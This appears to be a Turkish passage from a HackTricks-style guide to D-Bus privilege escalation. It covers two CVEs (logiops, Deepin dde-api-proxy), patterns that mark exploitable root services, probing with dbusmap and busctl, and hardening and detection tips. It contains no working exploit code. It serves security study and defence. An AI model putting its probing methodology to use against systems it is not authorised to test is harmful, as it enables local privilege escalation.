| Yıl | CVE | Bileşen | Temel neden | Saldırı açısından çıkarım |
|------|-----|-----------|------------|------------------|
| 2024 | CVE-2024-45752 | `logiops` ≤ 0.3.4 (`logid`) | Root olarak çalışan hizmet, ayrıcalıksız kullanıcıların yeniden yapılandırabildiği bir D-Bus arayüzü sunuyordu; buna saldırganın kontrolündeki makro davranışını yüklemek de dahildi. | Bir daemon, sistem veri yolu üzerinde **cihaz/profil/yapılandırma yönetimi** sunuyorsa yazılabilir yapılandırmayı ve makro özelliklerini yalnızca “ayarlar” olarak değil, kod yürütme araçları olarak değerlendirin. |
| 2025 | CVE-2025-23222 | Deepin `dde-api-proxy` ≤ 1.0.19 | Root olarak çalışan bir uyumluluk proxy’si, özgün çağıranın güvenlik bağlamını korumadan istekleri arka uç hizmetlerine iletiyordu; bu nedenle arka uçlar proxy’ye UID 0 olarak güveniyordu. | **Proxy / köprü / uyumluluk** D-Bus hizmetlerini ayrı bir hata sınıfı olarak değerlendirin: ayrıcalıklı çağrıları aktarıyorlarsa çağıranın UID/Polkit bağlamının arka uca nasıl ulaştığını doğrulayın. |

Dikkat edilmesi gereken kalıplar:
1. Hizmet, **sistem veri yolu üzerinde root olarak** çalışır.
2. Ya **hiç yetkilendirme kontrolü yoktur** ya da kontrol **yanlış özne** için yapılır.
3. Erişilebilen metot sonunda sistem durumunu değiştirir: paket yükleme, kullanıcı/grup değişiklikleri, önyükleyici yapılandırması, cihaz profili güncellemeleri, dosya yazma veya doğrudan komut yürütme.

Bir metoda erişilip erişilemediğini doğrulamak için `dbusmap --enable-probes` veya elle `busctl call` kullanın; ardından **hangi öznenin** gerçekten yetkilendirildiğini anlamak için hizmetin politika XML’ini ve Polkit eylemlerini inceleyin.

---

## <span class="translation-source-anchor" id="hardening--detection-quick-wins"></span>Güçlendirme ve Tespit İçin Hızlı Kazanımlar

* Herkes tarafından yazılabilir veya *send/receive* işlemlerine açık politikaları arayın:
  ```bash
  grep -R --color -nE '<allow (own|send_destination|receive_sender)="[^"]*"' /etc/dbus-1/system.d /usr/share/dbus-1/system.d
  ```
* Tehlikeli metotlar için Polkit zorunlu olsun – *root* proxy'leri bile `polkit_authority_check_authorization_sync()` işlevine kendi PID'leri yerine *çağıranın* PID'sini iletmelidir.
* Uzun süre çalışan yardımcı süreçlerin ayrıcalıklarını bırakın (veri yoluna bağlandıktan sonra ad alanlarını değiştirmek için `sd_pid_get_owner_uid()` kullanın).
* Bir servisi kaldıramıyorsanız en azından kapsamını özel bir Unix grubuyla *sınırlandırın* ve XML ilkesinde erişimi kısıtlayın.
* Savunma ekibi: anormallikleri tespit etmek için sistem veri yolu trafiğini `busctl capture > /var/log/dbus_$(date +%F).pcapng` komutuyla yakalayın ve Wireshark'a aktarın.

---

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Ubuntu Desktop'ta USBCreator D-Bus aracılığıyla ayrıcalık yükseltme](https://unit42.paloaltonetworks.com/usbcreator-d-bus-privilege-escalation-in-ubuntu-desktop/)
- [2] [CVE-2024-45752: D-Bus servisi, ayrıcalığı olmayan herhangi bir kullanıcının yapılandırma yapmasına izin veriyor](https://github.com/PixlOne/logiops/issues/473)
- [3] [dde-api-proxy: Deepin D-Bus Proxy Servisinde Kimlik Doğrulamayı Atlatma (CVE-2025-23222)](https://security.opensuse.org/2025/01/24/dde-api-proxy-privilege-escalation.html)
- [4] [D-Bus - Vikipedi](https://en.wikipedia.org/wiki/D-Bus)
- [5] [taviso/dbusmap - "D-Bus için Nmap"](https://github.com/taviso/dbusmap)
- [6] [initstring/uptux](https://github.com/initstring/uptux)
- [7] [dbus.freedesktop.org - D-Bus belgeleri](http://dbus.freedesktop.org/doc/dbus-specification.html)

{{#include ../../banners/hacktricks-training.md}}
